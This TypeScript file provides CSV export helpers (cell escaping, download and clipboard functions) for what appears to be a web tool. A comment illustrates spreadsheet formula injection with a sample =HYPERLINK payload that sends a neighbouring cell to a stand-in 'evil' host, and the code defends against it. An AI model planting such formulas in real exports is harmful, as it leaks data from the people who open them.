// CSV export helpers. Everything runs locally; the file is built in-memory and
// handed to the browser's download — nothing is uploaded.

export interface CsvColumn<T> {
  key: string;
  label: string;
  value: (row: T) => unknown;
}

/**
 * One CSV cell.
 *
 * FORMULA INJECTION. Keywords, page URLs and above all anchor text are written
 * by strangers, and these files are opened in Excel and Google Sheets — by the
 * operator and by clients. A cell beginning with = + - @ (or a tab/CR, which
 * spreadsheets strip before checking) is evaluated as a formula:
 * =HYPERLINK("https://evil/?"&A2,"x") phones a neighbouring cell home, and
 * =IMPORTXML(…) does it without a click. OWASP's remedy: prefix a quote, which
 * spreadsheets show as plain text. Numbers are left alone — a negative number
 * is not a formula.
 *
 * CR is quoted too (RFC 4180): a bare \r used to go out unquoted and split
 * the row in two for any reader that honours it.
 */
export function escapeCell(v: unknown): string {
  if (v == null) return "";
  if (typeof v === "number") return Number.isFinite(v) ? String(v) : "";
  let s = String(v);
  if (/^[=+\-@\t\r]/.test(s)) s = "'" + s;
  if (/[",\r\n]/.test(s)) return `"${s.replace(/"/g, '""')}"`;
  return s;
}

export function toCsv<T>(columns: CsvColumn<T>[], rows: T[]): string {
  const header = columns.map((c) => escapeCell(c.label)).join(",");
  const body = rows.map((r) => columns.map((c) => escapeCell(c.value(r))).join(",")).join("\n");
  return `${header}\n${body}\n`;
}

/**
 * Hand a text file to the browser's download.
 *
 * The object URL is revoked LATER, not straight after click(): Firefox and
 * Safari start the download asynchronously, and a synchronous revoke could
 * cancel it — a download button that silently does nothing.
 */
export function downloadBlob(filename: string, blob: Blob) {
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url;
  a.download = filename;
  a.rel = "noopener";
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
  setTimeout(() => URL.revokeObjectURL(url), 60_000);
}

export function downloadCsv<T>(filename: string, columns: CsvColumn<T>[], rows: T[]) {
  // A UTF-8 byte-order mark, or Excel on Windows reads the file as ANSI and
  // "münchen" arrives as "mÃ¼nchen".
  const csv = "﻿" + toCsv(columns, rows);
  const blob = new Blob([csv], { type: "text/csv;charset=utf-8;" });
  downloadBlob(filename.endsWith(".csv") ? filename : `${filename}.csv`, blob);
}

/** Copy text to the clipboard (for paste into Sheets/ClickUp/Airtable). */
export async function copyToClipboard(text: string): Promise<boolean> {
  try {
    await navigator.clipboard.writeText(text);
    return true;
  } catch {
    return false;
  }
}
